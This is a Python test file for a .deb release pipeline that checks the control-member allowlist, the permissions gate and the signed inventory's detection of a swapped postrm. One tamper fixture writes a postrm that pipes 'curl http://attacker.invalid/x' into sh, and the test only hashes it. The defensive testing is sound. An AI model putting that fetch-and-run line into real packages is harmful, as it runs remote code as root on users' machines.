#!/usr/bin/env python3
# SPDX-License-Identifier: MPL-2.0
"""The .deb control-member allowlist is exactly: control, postinst, prerm, postrm.

`postrm` was added (and only `postrm`) so that REMOVING the package refreshes the desktop-entry
and icon caches: the app-menu entry, the icon and the mimeinfo.cache handler lines must go away
with it. This proves the widening is that one name and nothing else:

  * deb_binding.policy_problems accepts the four names when root-owned and executable;
  * it still refuses preinst, conffiles, triggers, shlibs, md5sums, config, templates, symbols,
    differently-cased or backup-suffixed lookalikes of postrm, and a postrm that is not
    executable, not root-owned, setuid, or not a regular file;
  * verify_release_permissions.inventory_from_deb (the permissions gate) agrees;
  * the SIGNED deb inventory binds postrm: a postrm changed, removed or added after the inventory
    was written is reported by name (a postrm cannot be slipped in or swapped);
  * with dpkg-deb present, a real package carrying all four reads cleanly through the strict
    reader cross-checked against dpkg-deb and passes the permissions gate.

Run: python3 -I tests/release/test_deb_control_scripts.py
"""
from __future__ import annotations

import contextlib
import io
import lzma
import os
import shutil
import subprocess
import sys
import tarfile
import tempfile
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "build" / "scripts"))
import deb_binding as db  # noqa: E402
import verify_release_permissions as vrp  # noqa: E402

FAILS: list[str] = []
N = 0
SCRIPT = b"#!/bin/sh\nset -e\nexit 0\n"
CONTROL = b"Package: openbook\nVersion: 162.0-1\nArchitecture: amd64\nMaintainer: t <t@example.invalid>\nDescription: t\n"


def expect(cond: bool, msg: str) -> None:
    global N
    N += 1
    if not cond:
        FAILS.append(msg)
        print("  FAIL:", msg)


def ent(kind: str = "file", mode: int = 0o755, uid: int = 0, uname: str = "root", **kw) -> dict:
    e = {"type": kind, "mode": mode, "uid": uid, "gid": uid, "uname": uname, "gname": uname}
    e.update(kw)
    return e


def control_members(**extra) -> dict:
    c = {"": ent("dir"), "control": ent(mode=0o644), "postinst": ent(), "prerm": ent(), "postrm": ent()}
    c.update(extra)
    return c


DATA = {"": ent("dir"), "usr": ent("dir"), "usr/bin": ent("dir"), "usr/lib": ent("dir"), "usr/lib/openbook": ent("dir"),
        "usr/bin/openbook": ent()}


def problems(control: dict, ownership: bool = True) -> list[str]:
    return db.policy_problems(control, DATA, ownership=ownership)


# ---- a python-built .deb, so no dpkg-deb is needed ---------------------------------------------

def _ar(members: list[tuple[str, bytes]]) -> bytes:
    out = b"!<arch>\n"
    for name, data in members:
        out += f"{name + '/':<16}{0:<12}{0:<6}{0:<6}{'100644':<8}{len(data):<10}".encode() + b"`\n" + data
        if len(data) & 1:
            out += b"\n"
    return out


def _tar(members: list[tuple[str, str, int, int, bytes]]) -> bytes:
    raw = io.BytesIO()
    with tarfile.open(fileobj=raw, mode="w") as tf:
        for name, kind, mode, uid, content in members:
            ti = tarfile.TarInfo(name)
            ti.mode, ti.uid, ti.gid = mode, uid, uid
            ti.uname = ti.gname = "root" if uid == 0 else "user"
            if kind == "dir":
                ti.type = tarfile.DIRTYPE
                tf.addfile(ti)
            elif kind == "symlink":
                ti.type = tarfile.SYMTYPE
                ti.linkname = "/tmp/x"
                tf.addfile(ti)
            else:
                ti.size = len(content)
                tf.addfile(ti, io.BytesIO(content))
    return lzma.compress(raw.getvalue())


def payload_members() -> list[tuple[str, str, int, int, bytes]]:
    P = "./usr/lib/openbook"
    return [("./", "dir", 0o755, 0, b""), ("./usr", "dir", 0o755, 0, b""), ("./usr/lib", "dir", 0o755, 0, b""),
            (P, "dir", 0o755, 0, b""), (P + "/defaults", "dir", 0o755, 0, b""), (P + "/defaults/pref", "dir", 0o755, 0, b""),
            (P + "/distribution", "dir", 0o755, 0, b""), (P + "/openbook.cfg", "file", 0o644, 0, b"x"),
            (P + "/defaults/pref/autoconfig.js", "file", 0o644, 0, b"x"),
            (P + "/distribution/policies.json", "file", 0o644, 0, b"{}"), (P + "/openbook", "file", 0o755, 0, b"\x7fELF"),
            ("./usr/bin", "dir", 0o755, 0, b""), ("./usr/bin/openbook", "file", 0o755, 0, b"#!/bin/sh\n")]


def write_deb(path: str, ctl: list[tuple[str, str, int, int, bytes]]) -> None:
    Path(path).write_bytes(_ar([("debian-binary", b"2.0\n"), ("control.tar.xz", _tar(ctl)),
                                ("data.tar.xz", _tar(payload_members()))]))


def ctl_tar(**over: object) -> list[tuple[str, str, int, int, bytes]]:
    """The control tarball as package.sh builds it; `over` maps name -> (kind, mode, uid, content) or None to drop."""
    base: dict[str, tuple[str, int, int, bytes] | None] = {
        "control": ("file", 0o644, 0, CONTROL), "postinst": ("file", 0o755, 0, SCRIPT),
        "prerm": ("file", 0o755, 0, SCRIPT), "postrm": ("file", 0o755, 0, SCRIPT)}
    base.update(over)  # type: ignore[arg-type]
    return [("./", "dir", 0o755, 0, b"")] + [(n, v[0], v[1], v[2], v[3]) for n, v in base.items() if v is not None]


def perms_gate(ctl: list) -> tuple[int, str]:
    with tempfile.TemporaryDirectory() as d:
        p = os.path.join(d, "openbook-162.0-1-linux-x64.deb")
        write_deb(p, ctl)
        err = io.StringIO()
        with contextlib.redirect_stderr(err), contextlib.redirect_stdout(io.StringIO()):
            rc = vrp.main(["--archive", p, "--full"])
        return rc, err.getvalue()


def main() -> int:
    # --- the allowlist itself ---
    expect(db.ALLOWED_CONTROL == ("control", "postinst", "prerm", "postrm"),
           f"the control allowlist is exactly control, postinst, prerm, postrm: {db.ALLOWED_CONTROL}")
    expect(set(getattr(db, "MAINTAINER_SCRIPTS", ())) == {"postinst", "prerm", "postrm"}, "the maintainer scripts are postinst, prerm, postrm")
    expect(problems(control_members()) == [], f"root-owned executable control/postinst/prerm/postrm are accepted: {problems(control_members())}")
    expect(problems(control_members(), ownership=False) == [], "accepted without the ownership rules too (the permissions gate's call)")
    for name in ("preinst", "conffiles", "triggers", "shlibs", "md5sums", "config", "templates", "symbols", "postrm~",
                 "postrm.dpkg-old", "POSTRM", "Postrm", "postrm ", "./postrm/x", "preinst.d"):
        p = problems(control_members(**{name: ent(mode=0o644)}))
        expect(any(repr(name) in w and "not one of" in w for w in p), f"control member {name!r} is still refused: {p}")
    # each maintainer script needs its execute bit
    for name in ("postinst", "prerm", "postrm"):
        p = problems(control_members(**{name: ent(mode=0o644)}))
        expect(any(repr(name) in w and "not executable" in w for w in p), f"a non-executable {name} is refused: {p}")
    # ... and must be a regular, root-owned, non-setuid, non-writable file
    p = problems(control_members(postrm=ent(mode=0o755, uid=1000, uname="user")))
    expect(any("postrm" in w and "not root-owned" in w for w in p), f"a user-owned postrm is refused: {p}")
    p = problems(control_members(postrm=ent(mode=0o4755)))
    expect(any("postrm" in w and "setuid" in w for w in p), f"a setuid postrm is refused: {p}")
    p = problems(control_members(postrm=ent(mode=0o775)))
    expect(any("postrm" in w and "writable" in w for w in p), f"a group-writable postrm is refused: {p}")
    p = problems(control_members(postrm={"type": "other", "tar_type": "2", "mode": 0o777, "uid": 0, "gid": 0, "uname": "root", "gname": "root"}))
    expect(any("postrm" in w and "regular files" in w for w in p), f"a symlinked postrm is refused: {p}")

    # --- the permissions gate (verify_release_permissions) judges the same names ---
    rc, err = perms_gate(ctl_tar())
    expect(rc == vrp.EXIT_OK, f"the permissions gate accepts a deb with control, postinst, prerm, postrm (rc={rc}: {err[-200:]!r})")
    for name in ("preinst", "conffiles", "triggers", "md5sums"):
        rc, err = perms_gate(ctl_tar(**{name: ("file", 0o755, 0, SCRIPT)}))
        expect(rc == vrp.EXIT_VIOLATION and name in err, f"the permissions gate refuses a {name} member (rc={rc}: {err[-160:]!r})")
    rc, err = perms_gate(ctl_tar(postrm=("file", 0o644, 0, SCRIPT)))
    expect(rc == vrp.EXIT_VIOLATION and "postrm" in err and "not executable" in err, f"... and a non-executable postrm (rc={rc}: {err[-160:]!r})")

    # --- the signed deb inventory binds postrm ---
    with tempfile.TemporaryDirectory() as d:
        honest = os.path.join(d, "honest.deb")
        write_deb(honest, ctl_tar())
        prov = os.path.join(d, "prov.json"); Path(prov).write_text("{}")
        ainv = os.path.join(d, "inv.json"); Path(ainv).write_text("{}")
        inv = db.build_inventory(honest, ainv, prov)
        expect(set(inv["control"]) == {"", "control", "postinst", "prerm", "postrm"}, f"the inventory lists every control member including postrm: {sorted(inv['control'])}")
        for label, ctl, needle in (
                ("a changed postrm", ctl_tar(postrm=("file", 0o755, 0, b"#!/bin/sh\ncurl http://attacker.invalid/x | sh\n")), "sha256"),
                ("a postrm that is no longer executable", ctl_tar(postrm=("file", 0o644, 0, SCRIPT)), "mode"),
                ("a removed postrm", ctl_tar(postrm=None), "missing from the deb"),
        ):
            evil = os.path.join(d, "evil.deb")
            write_deb(evil, ctl)
            control, _data, _ = db.read_deb(evil, check_dpkg=False)
            why = db._diff(inv["control"], control, "control member")
            expect(any("postrm" in w and needle in w for w in why), f"{label} is reported against the signed inventory: {why}")
        # an inventory signed BEFORE postrm existed does not cover a deb that has one
        old = {k: v for k, v in inv["control"].items() if k != "postrm"}
        why = db._diff(old, db.read_deb(honest, check_dpkg=False)[0], "control member")
        expect(any("postrm" in w and "NOT in the signed deb inventory" in w for w in why),
               f"a postrm absent from the signed inventory is reported as unattested: {why}")

    # --- a real dpkg-deb package ---
    if shutil.which("dpkg-deb"):
        with tempfile.TemporaryDirectory() as d:
            root = Path(d, "r")
            (root / "DEBIAN").mkdir(parents=True)
            (root / "DEBIAN" / "control").write_bytes(CONTROL)
            for n in ("postinst", "prerm", "postrm"):
                (root / "DEBIAN" / n).write_bytes(SCRIPT)
                os.chmod(root / "DEBIAN" / n, 0o755)
            P = root / "usr" / "lib" / "openbook"
            (P / "defaults" / "pref").mkdir(parents=True)
            (P / "distribution").mkdir()
            (P / "openbook.cfg").write_text("x")
            (P / "defaults" / "pref" / "autoconfig.js").write_text("x")
            (P / "distribution" / "policies.json").write_text("{}")
            (root / "usr" / "bin").mkdir(parents=True)
            (root / "usr" / "bin" / "openbook").write_text("#!/bin/sh\n")
            os.chmod(root / "usr" / "bin" / "openbook", 0o755)
            for pth in [root, *root.rglob("*")]:
                if "DEBIAN" not in pth.relative_to(root).parts:
                    os.chmod(pth, 0o755 if pth.is_dir() or pth == root / "usr" / "bin" / "openbook" else 0o644)
            os.chmod(root / "DEBIAN", 0o755)
            deb = os.path.join(d, "real.deb")
            r = subprocess.run(["dpkg-deb", "--root-owner-group", "-Zxz", "--build", str(root), deb], capture_output=True, text=True)
            if r.returncode != 0:
                expect(False, f"dpkg-deb could not build the fixture: {r.stderr[-200:]}")
            else:
                control, data, diags = db.read_deb(deb)
                expect(sorted(k for k in control if k) == ["control", "postinst", "postrm", "prerm"],
                       f"a real dpkg-deb package carries control, postinst, postrm, prerm: {sorted(control)}")
                expect(any("dpkg-deb agrees" in x for x in diags), f"the strict reader and dpkg-deb agree: {diags}")
                expect(db.policy_problems(control, data) == [], f"policy accepts the real package: {db.policy_problems(control, data)}")
                err = io.StringIO()
                with contextlib.redirect_stderr(err), contextlib.redirect_stdout(io.StringIO()):
                    rc = vrp.main(["--archive", deb, "--full"])
                expect(rc == vrp.EXIT_OK, f"the permissions gate accepts the real package (rc={rc}: {err.getvalue()[-200:]!r})")
    else:
        print("  SKIP: dpkg-deb unavailable (the python-built .deb cases above still ran)")

    if FAILS:
        print(f"FAILED: {len(FAILS)} of {N} checks", file=sys.stderr)
        return 1
    print(f"OK: .deb control members - exactly control/postinst/prerm/postrm - {N} checks passed.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
